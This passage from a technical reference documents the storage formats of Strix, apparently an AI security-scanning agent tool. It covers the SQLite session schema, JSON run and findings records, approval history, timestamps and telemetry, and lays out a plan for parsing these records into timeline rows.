- `strix_runs/<run>/strix.log`: the log, in local time.

#### What survives a delete

Strix has no command that deletes a run; a run goes when its folder is removed by hand, which
takes `agents.db` with it. Inside a live run, an agent's conversation is rewritten, not appended,
in these cases, each by clearing the agent's session and adding the kept items back
([sessions.py:101-156](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/sessions.py#L101-L156)):

- automatic compaction, on by default (`STRIX_CONTEXT_AUTO_COMPACT`), which replaces the older
  items with one summary item
  ([compaction.py:394-395](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/llm/compaction.py#L394-L395),
  [settings.py:194](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L194));
- the image budget, which replaces all but the last three screenshots with a text placeholder
  ([execution.py:828](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/execution.py#L828),
  [settings.py:218](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L218));
- an image the model refused, which replaces every image with a placeholder
  ([execution.py:900](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/execution.py#L900));
- a crashed model run, whose partial history is written back as the items from before the run
  plus the run's replay
  ([execution.py:204-224](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/execution.py#L204-L224)).

A rewrite deletes the agent's `agent_messages` rows and its `agent_sessions` row, then inserts the
kept items again
([sqlite_session.py:331-346](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/memory/sqlite_session.py#L331-L346),
[sqlite_session.py:181-204](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/memory/sqlite_session.py#L181-L204)),
so the kept rows carry new, higher row ids (the key is `AUTOINCREMENT`, so ids are never reused)
and new `created_at` values, and the session row's `created_at` becomes the rewrite time. After a
compaction the database holds the summary and the recent turns only. The deleted rows' bytes may
survive in the WAL file or in free pages until they are overwritten; that was not tested.

What remains of the compacted turns: `strix.log` (tool and model lines at DEBUG), the stores of
`.state/`, the findings and, when enabled, `run.json` `tool_calls` and `llm_requests` timings. A
withdrawn finding leaves its entry in `run.json` `deleted_vulnerability_reports` and its id is
never reused, though its Markdown file is removed
([state.py:584-632](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L584-L632)).
A deleted note or to-do leaves only the tool call that created it in `agents.db`
([notes/tools.py:324-331](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/notes/tools.py#L324-L331)).
The approval history lives outside the run folder, so it outlives the run's deletion. The parser
reads all of these
([Secondary sources](../docs/timeline-output.md#secondary-sources)).

### Record schema

#### agents.db

Strix passes no table names, so the SDK's defaults `agent_sessions` and `agent_messages` apply
([sessions.py:45](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/sessions.py#L45),
[sqlite_session.py:30-37](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/memory/sqlite_session.py#L30-L37)).
The schema
([sqlite_session.py:147-179](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/memory/sqlite_session.py#L147-L179)):

```sql
CREATE TABLE IF NOT EXISTS agent_sessions (
    session_id TEXT PRIMARY KEY,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);
CREATE TABLE IF NOT EXISTS agent_messages (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    session_id TEXT NOT NULL,
    message_data TEXT NOT NULL,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (session_id) REFERENCES agent_sessions (session_id) ON DELETE CASCADE
);
CREATE INDEX IF NOT EXISTS idx_agent_messages_session_id ON agent_messages (session_id, id);
```

`AUTOINCREMENT` also makes SQLite keep a `sqlite_sequence` table. Each write inserts the session
row if missing (`INSERT OR IGNORE`), inserts one `agent_messages` row per item with only
`session_id` and `message_data` given, then sets `agent_sessions.updated_at = CURRENT_TIMESTAMP`
([sqlite_session.py:181-204](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/memory/sqlite_session.py#L181-L204)).
Every row of one write therefore has the same `created_at`, to the second; order within a session
is `id`. `message_data` is `json.dumps(item)` with Python's defaults, so `", "` and `": "`
separators and non-ASCII characters escaped as `\uXXXX`
([sqlite_session.py:189](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/memory/sqlite_session.py#L189)).
A default `CURRENT_TIMESTAMP` is stored as the text `YYYY-MM-DD HH:MM:SS` in UTC
([SQLite: The DEFAULT clause](https://www.sqlite.org/lang_createtable.html#the_default_clause),
fetched 2026-12-13); Strix's reader treats a value with no zone as UTC
([history.py:62-72](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/history.py#L62-L72))
and selects `id, session_id, message_data, created_at ... order by id`
([history.py:38-40](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/history.py#L38-L40)).

`agent_messages`:

| Key | Type | Values | Since |
| --- | --- | --- | --- |
| `id` | number | integer, ascending across all sessions of the file, never reused | |
| `session_id` | string | the agent id, 8 hex digits | |
| `message_data` | string | one item as JSON text | |
| `created_at` | string | `YYYY-MM-DD HH:MM:SS`, UTC, seconds | |

`agent_sessions`:

| Key | Type | Values | Since |
| --- | --- | --- | --- |
| `session_id` | string | the agent id | |
| `created_at` | string | `YYYY-MM-DD HH:MM:SS`, UTC: the first write, or the last rewrite | |
| `updated_at` | string | `YYYY-MM-DD HH:MM:SS`, UTC: the last write | |

`message_data` is one OpenAI Responses input item. The shapes Strix writes or reads:

| Item | Keys | Source |
| --- | --- | --- |
| user or assistant message | `role` (`user`, `assistant`), `content` string or list of parts with `text`, optional `type` `message` | [live_view.py:248-270](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/live_view.py#L248-L270), [live_view.py:474-484](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/live_view.py#L474-L484) |
| tool call | `type` `function_call`, `call_id` (else `id`), `name`, `arguments` (JSON text) | [live_view.py:272-282](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/live_view.py#L272-L282) |
| tool result | `type` `function_call_output`, `call_id`, `output` (text: JSON from Strix's tools, the SDK's text form from `exec_command` (see [Fixtures](#fixtures)), or a list of `input_text` and `input_image` blocks) | [live_view.py:284-293](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/live_view.py#L284-L293), [sessions.py:65-86](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/sessions.py#L65-L86) |
| reasoning | `type` `reasoning` | [compaction.py:179](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/llm/compaction.py#L179) |

Other keys the SDK adds to assistant items (`id`, `status`, part `type` and `annotations`) come
from the `openai` package's response types, which the SDK imports and neither clone holds.

User items Strix injects are told apart by their opening text. An agent's first user item is its
task. A message from the operator is a plain user item; one from another agent or the system is
wrapped as `[Message from <name> (<id>) | type=<type> | priority=<p>]`
([agents.py:708-725](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/agents.py#L708-L725)).
`== Inherited context from parent` opens a sub-agent's inherited context; fixed
no-tool-call nudges and `[NOTICE]`, `[URGENT]` and `[CRITICAL]` turn and cost budget warnings
follow
([live_view.py:450-471](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/live_view.py#L450-L471));
and `<conversation-checkpoint>` opens a compaction summary
([compaction.py:34](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/llm/compaction.py#L34),
[compaction.py:278-286](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/llm/compaction.py#L278-L286)).
A tool result whose JSON has `"success": false` is a failed call
([live_view.py:531-534](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/live_view.py#L531-L534)).
An action blocked by approvals has the result text
`Blocked by action approvals (<reason>): this action did not run. ...`
([action_approvals.py:524-529](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/action_approvals.py#L524-L529)).

#### agents.json

One JSON object, rewritten whole, non-ASCII characters kept as they are
([agents.py:736-760](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/agents.py#L736-L760),
[agents.py:799](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/agents.py#L799)):

| Key | Type | Values | Since |
| --- | --- | --- | --- |
| `statuses` | object | agent id to `running`, `waiting`, `completed`, `stopped`, `crashed`, `failed`, `budget_paused` ([agents.py:26](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/agents.py#L26)) | |
| `parent_of` | object | agent id to parent id, `null` for the root | |
| `names` | object | agent id to name | |
| `metadata` | object | agent id to `{task, skills, model?, effort?}` ([agents.py:351-356](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/agents.py#L351-L356)) | |
| `pending_counts`, `recovery_counts`, `idle_resume_counts` | object | agent id to number | |
| `wait_kinds` | object | agent id to `user`, `agents`, `stalled` ([agents.py:39](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/agents.py#L39)) | |
| `mailboxes` | object | agent id to undelivered messages `{id?, from, content, type, priority, filed_report_ids?}` ([agents_graph/tools.py:228-237](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/agents_graph/tools.py#L228-L237), [agents_graph/tools.py:720-729](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/agents_graph/tools.py#L720-L729)) | |
| `errors` | object | agent id to error text | |
| `budget_stopped`, `reserve_stopped`, `budget_paused`, `operator_paused`, `operator_hold` | boolean | | |
| `pause_reason`, `pause_detail` | string or null | | |

#### run.json

Written at setup
([scan_setup.py:338-361](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/scan_setup.py#L338-L361))
and merged with the report state's record
([state.py:227-236](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L227-L236),
[state.py:769-806](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L769-L806)),
indented JSON with non-ASCII characters kept
([writer.py:132-136](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/writer.py#L132-L136)):

| Key | Type | Values | Since |
| --- | --- | --- | --- |
| `run_id`, `run_name` | string | the run name | |
| `status` | string | `running`, `completed`, `stopped`, `interrupted`, `failed` ([main.py:528-532](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/main.py#L528-L532), [state.py:791-803](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L791-L803)) | |
| `start_time`, `end_time` | string or null | ISO 8601 UTC with `+00:00`, microseconds | |
| `auth_mode` | string | `api_key`, `subscription` | |
| `targets_info` | array | `{type, details, original}`; `type` `web_application`, `repository`, `local_code`, `ip_address`, `api_spec` ([utils.py:477-522](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/utils.py#L477-L522)) | |
| `scan_mode`, `scope_mode`, `diff_base` | string or null | | |
| `instruction`, `user_instruction` | string or null | the opening instruction; `user_instruction` is the user's own text | |
| `non_interactive` | boolean | | |
| `local_sources` | array | `{source_path, workspace_subdir, protect_metadata, read_only?}` | |
| `workspace_files`, `skills` | array | | |
| `workspace_mount` | string or null | | |
| `diff_scope` | object | | |
| `llm_usage` | object | the SDK usage keys below, plus `cost`, `observed_cost`, `providers` (name to `{requests, input_tokens, cached_tokens, cost, cache_misses, missed_tokens}`), `agents[]` with the SDK usage keys plus `agent_id`, `agent_name`, `model`, `cost`, `estimated_cost` ([usage.py:167-201](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/usage.py#L167-L201), [usage.py:44-54](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/usage.py#L44-L54)) | |
| `scan_results` | object | `scan_completed`, `executive_summary`, `methodology`, `technical_analysis`, `recommendations`, `success` ([state.py:724-734](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L724-L734)) | |
| `mcp_connections`, `mcp_connection_status` | array | | |
| `deleted_vulnerability_reports` | array | `{id, title, severity, filed_at, deleted_at, reason, filed_by_agent_id?, agent_id?, agent_name?}`; `deleted_at` is `YYYY-MM-DD HH:MM:SS UTC` ([state.py:584-597](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L584-L597)) | |
| `llm_requests` | array | `{started_at, agent_id, model, provider, outcome, status, duration_ms, ttft_ms, input_tokens, cached_tokens, output_tokens, retry_attempt}`, only with `STRIX_RUN_RECORD_TIMINGS` ([state.py:1025-1046](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L1025-L1046), [settings.py:225](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L225)) | |
| `tool_calls` | array | `{started_at, agent_id, tool, duration_ms}`, same switch ([state.py:1049-1063](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L1049-L1063), [runner.py:529](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/runner.py#L529)) | |

The SDK usage keys, in `llm_usage` and in each `llm_usage.agents[]` entry, come from
`agents.usage.serialize_usage`
([usage.py:8](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/usage.py#L8),
[usage.py:307-333](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/usage.py#L307-L333)):
`requests`, `input_tokens`, `input_tokens_details` (a one-element array of `{cached_tokens,
cache_write_tokens, ...}`), `output_tokens`, `output_tokens_details` (a one-element array,
`{reasoning_tokens: 0}` when empty), `total_tokens`, and `request_usage_entries`, one object per
model call with `input_tokens`, `output_tokens`, `total_tokens`, `input_tokens_details` and
`output_tokens_details` (objects, not arrays). A details object holds whatever the provider's
details model dumps, with `cached_tokens` and `cache_write_tokens` always set
([usage.py:288-304](https://github.com/openai/openai-agents-python/blob/a2d82707d94bfcf2ffbcc62ea9746c5fb183804f/src/agents/usage.py#L288-L304)).
All counts are integers; no usage entry carries a time.

#### Findings

`vulnerabilities.json` is an array of reports `{id, title, severity, timestamp}` plus, when given,
`description`, `impact`, `target`, `technical_analysis`, `poc_description`, `poc_script_code`,
`remediation_steps`, `evidence`, `assumptions`, `counterevidence`, `confidence`,
`confidence_rationale`, `severity_change_conditions`, `fix_effort`, `cvss`, `cvss_breakdown`,
`endpoint`, `method`, `cve`, `cwe`, `code_locations`, `http_exchange_ids`, `fix_verification`,
`fix_pr_body`, `dependency_metadata`, `agent_id`, `agent_name`, and always `finding_class`
([state.py:365-428](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L365-L428)).
`id` is `vuln-NNNN`
([state.py:445-457](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L445-L457)).
A revision adds `updated_at` and `update_history[]` of `{timestamp, fields, dropped_fields?,
reason?, agent_id?, agent_name?, previous_severity?, previous_cvss?, previous_confidence?}`
([state.py:509-535](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L509-L535)).
`vulnerabilities.csv` has the columns `id, title, severity, timestamp, file` with CRLF line ends
([writer.py:169-184](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/writer.py#L169-L184)).

#### Approval history records

One JSON object per line: `agent_id`, `content`, `timestamp` (ISO 8601 UTC with `+00:00`,
microseconds), and `summary` when the event had one
([approval_history.py:31-36](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/approval_history.py#L31-L36)).
`content` is one of `Approved by you`, `Approved by a person`, `Denied by you`,
`Denied by a person`, `Allowed: no answer within <n> minutes`,
`Blocked: no answer within <n> minutes`, `Blocked: agent or scan stopped`,
`Blocked automatically (<category>)`
([runtime.py:291-309](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/runtime.py#L291-L309)),
the category one of `deletes data`, `changes target`, `disrupts service`, `safe` with `_` turned
to spaces
([action_approvals.py:51](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/action_approvals.py#L51)).
`summary` is the action as the approval request described it.

### Joins and timestamps

- Agent: `agent_messages.session_id` = the keys of every `agents.json` map; the root is the agent
  whose `parent_of` is `null`; ids are 8 hex digits
  ([runner.py:452](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/runner.py#L452),
  [execution.py:431](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/execution.py#L431)).
  The run is the folder; the run name is `run.json` `run_name`.
- Tool call to result: `call_id` within one `session_id` only; the same `call_id` can occur in two
  agents
  ([test_viewer.py:144-182](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/tests/test_viewer.py#L144-L182)).
- Parent and sub-agent: `parent_of`; a child's completion report reaches the parent as a user item
  `[Message from <child name> (<child id>) | type=completion | ...]`.
- Finding to agent: `vulnerabilities.json` `agent_id`; to HTTP traffic: `http_exchange_ids`
  (Caido ids, inside the container, gone with it).
- Approval history to run: `sha256(<absolute run folder path>)[:32]`, only when the original path
  is known; to agent: `agent_id`.
- Project: `run.json` `local_sources[].source_path` and `targets_info`; else the run folder's
  parent.
- Time: `agent_messages.created_at` `YYYY-MM-DD HH:MM:SS` UTC to the second, the time of the
  write or of the last rewrite ([agents.db](#agentsdb)); `run.json` `start_time`, `end_time` and
  the `started_at` values ISO UTC with microseconds; `vulnerabilities.json` `timestamp`,
  `updated_at`, the `update_history` and `deleted_vulnerability_reports` times and the coverage
  `created_at` `YYYY-MM-DD HH:MM:SS UTC` (seconds); the other `.state` stores ISO UTC with
  microseconds; `strix.log` `YYYY-MM-DD HH:MM:SS.mmm` in the host's local time with no zone
  ([logging.py:46-47](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/logging.py#L46-L47));
  `update-check.json` `checked_at` Unix seconds.
- Not joinable: an item's turn within a rewritten session to its original time; `strix.log` to
  UTC without the host's zone.

### Other stores

#### strix.log

`<date> <time>.<ms> <LEVEL> <scan_id> <agent_id> <logger>: <message>`
([logging.py:46](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/logging.py#L46)),
DEBUG and above, `-` for an id not set. It names the resolved model
(`LLM model resolved: <model>`,
[runner.py:356](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/runner.py#L356)),
each agent's registration with its parent
([agents.py:358](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/agents.py#L358)),
the sandbox container's short id
([docker_client.py:290-294](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/runtime/docker_client.py#L290-L294))
and each finding's id and title
([state.py:434](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/report/state.py#L434)).

#### Tool stores in .state

- `todos.json`: agent id to to-do id (6 characters) to `{title, description, priority, status,
  created_at, updated_at, completed_at}`; `priority` `low`, `normal`, `high`, `critical`;
  `status` `pending`, `in_progress`, `done`
  ([todo/tools.py:20-21](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/todo/tools.py#L20-L21),
  [todo/tools.py:328-338](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/todo/tools.py#L328-L338)).
- `notes.json`: note id (6 hex) to `{title, content, category, tags, created_at, updated_at,
  agent_id?, agent_name?}`; `category` `general`, `findings`, `methodology`, `questions`, `plan`,
  `wiki`
  ([notes/tools.py:24](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/notes/tools.py#L24),
  [notes/tools.py:211-223](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/notes/tools.py#L211-L223)).
- `test_objects.json`: identifier to `{kind, source, agent_id, agent_name, details,
  created_at}`
  ([test_objects/tools.py:155-163](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/test_objects/tools.py#L155-L163));
  `test_objects.csv` has `identifier, kind, source, created_at, agent, details`.
- `threat_models.json`: target to `{target, written_at, written_by, content, amendments?}`, each
  amendment `{at, by, content}`
  ([threat_model/tools.py:367-372](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/threat_model/tools.py#L367-L372),
  [threat_model/tools.py:443-445](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/threat_model/tools.py#L443-L445)).
- `coverage.json`: entry id (6 hex) to `{surface, risk_area, outcome, created_at, evidence?,
  agent_id?, agent_name?, updated_at?, history?}`
  ([coverage/tools.py:206-217](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/coverage/tools.py#L206-L217),
  [coverage/tools.py:287-299](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/coverage/tools.py#L287-L299)).

#### Copies that leave the host

- The configured LLM provider receives every conversation; the SDK's own tracing upload is turned
  off
  ([models.py:737](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/models.py#L737)).
- Telemetry, on by default, off with `STRIX_TELEMETRY=0` in the environment or in the
  `cli-config.json` `env` block
  ([settings.py:224](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/settings.py#L224),
  [loader.py:37-53](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/config/loader.py#L37-L53),
  [telemetry/README.md:31-37](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/README.md#L31-L37)):
  PostHog and Scarf
  ([posthog.py:26](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/posthog.py#L26),
  [posthog.py:38-49](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/posthog.py#L38-L49),
  [scarf.py:29](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/scarf.py#L29)),
  with a per-process random id, OS, architecture, versions, model name, scan mode, finding counts
  by severity and CWE; no prompt, target or path
  ([_common.py:14](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/_common.py#L14),
  [_common.py:50-56](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/telemetry/_common.py#L50-L56),
  [scan_setup.py:319-330](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/scan_setup.py#L319-L330)).
  Telemetry is not a copy of the conversation.
- The update check calls GitHub's release API and PyPI daily, off with `STRIX_NO_UPDATE_CHECK`
  or a CI variable
  ([update_check.py:48-52](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/update_check.py#L48-L52),
  [update_check.py:101-108](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/update_check.py#L101-L108)).
- On request only: the viewer sends an encrypted PDF report with the run name and target to the
  relay at `STRIX_APP_URL`
  ([viewer/auth.py:232-239](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/viewer/auth.py#L232-L239));
  `strix cloud` uploads a zip of the source tree.

### Format versions

One shape at the reviewed commit; the `v1.8.1` tag writes the same files byte for byte
([Source and evidence](#source-and-evidence)). Earlier releases were not read.

### Secrets

- `agents.db`: tool arguments and results can hold credentials the agents found or were given in
  the instruction; `run.json` `instruction` and `user_instruction`, `strix.log` and the approval
  history, `.strix/approval-history/*.jsonl`, the same. No key is a secret by name.
- `test_objects.json` drops detail names that look like credentials
  ([test_objects/tools.py:114-123](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/tools/test_objects/tools.py#L114-L123)).
- The home credential files are under [Credentials](#credentials).

### Parser plan

Globs, relative to wherever the run folders were found: `strix_runs/*/.state/agents.db` (with
`-wal` and `-shm`), `strix_runs/*/.state/agents.json`, `strix_runs/*/run.json`, and under the home
`.strix/approval-history/*.jsonl`. One session per `(run name, agent id)`.

| Column | Source |
| --- | --- |
| timestamp_utc | `agent_messages.created_at` (UTC); the opening instruction at `run.json` `start_time` |
| session_id | `<run_name>/<session_id>` |
| project_path | `run.json` `local_sources[0].source_path`, else the run folder's parent |
| git_branch | empty |
| turn_type | `role` `user` → user for the root agent's first item and for a plain operator message, system for a sub-agent's first item and for every prefixed item above; `assistant` → assistant; `function_call` → tool_use; `function_call_output` → tool_result; `reasoning` → thinking |
| model | `agents.json` `metadata.<id>.model`, else `run.json` `llm_usage.agents[].model` |
| tool_name, tool_use_id | `name` / `call_id`; the result takes the call's name by `call_id` within the agent |
| text | message text parts; `arguments` parsed, `cmd` or `command` when present, else JSON; `output` text, `input_image` blocks as `[image]` |

Each agent's first row is a `system` row `agent <name> (<id>) parent=<parent id> task=<task>`
from `agents.json`.

#### Permission rows

Each approval history line becomes `permission decision: <content> (<summary>)` for its `agent_id`
at its `timestamp`; each `function_call_output` starting `Blocked by action approvals (` becomes
`permission decision: denied (<reason>)` after its tool_result row. The approval setting itself
is in the environment or `cli-config.json` (`STRIX_ACTION_APPROVALS`,
`STRIX_ACTION_APPROVAL_MODE`), read as one `system` row at the file's modification time.

#### Model rows

`model: <model>` at each agent's first row from `agents.json` metadata or `llm_usage.agents`; the
run's model from `strix.log` `LLM model resolved:` when the log is present. `STRIX_LLM` in
`cli-config.json` is the configured default, a `system` row at the file's modification time.

#### Past-use rows and secondary sources

Secondary: `strix.log`, `vulnerabilities.json` (a `system` row per finding and per
`update_history` entry, at their UTC times), `run.json` `deleted_vulnerability_reports`,
`tool_calls` and `llm_requests`, and the `.state` stores at their `created_at`. A compaction
summary item is a `system` row `compacted history: <summary>`.

#### Sync, relay and origin rows

The agent records none per session. `platform-auth.json` present gives one `system` row
`signed in to Strix cloud (<app_url>)` at the file's modification time.

#### Scratch directory rows

`run.json` `targets_info[].details.cloned_repo_path` gives one `system` row
`repository cloned to <path>` at `start_time`.

#### Deletion rows

`run.json` `deleted_vulnerability_reports` entries give `finding withdrawn: <id> <title>
(<reason>)` at `deleted_at`. A rewrite leaves no marker beyond the summary item of a compaction.

#### Bad-line rows

A `message_data` that is not JSON or not an object gives
`parser: unparseable record <id> (<reason>): <text>`, as Strix's reader skips it
([history.py:51-58](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/interface/tui/history.py#L51-L58));
an approval history line likewise. An `agents.db` without `agent_messages` gives
`parser: agents.db has no agent_messages table`.

#### Fixtures

Synthetic records in the shapes the source writes. `.state/agents.db`, `agent_messages` rows
(`id`, `session_id`, `message_data`, `created_at`). The `create_agent` result is the spawner's
return
([execution.py:470-476](https://github.com/usestrix/strix/blob/6fd105fb8ed968a7c9f1a9e850c720f64f6e8053/strix/core/execution.py#L470-L476)).
The `exec_command` result is the SDK's text form: lines `Chunk ID: <6 hex>`,
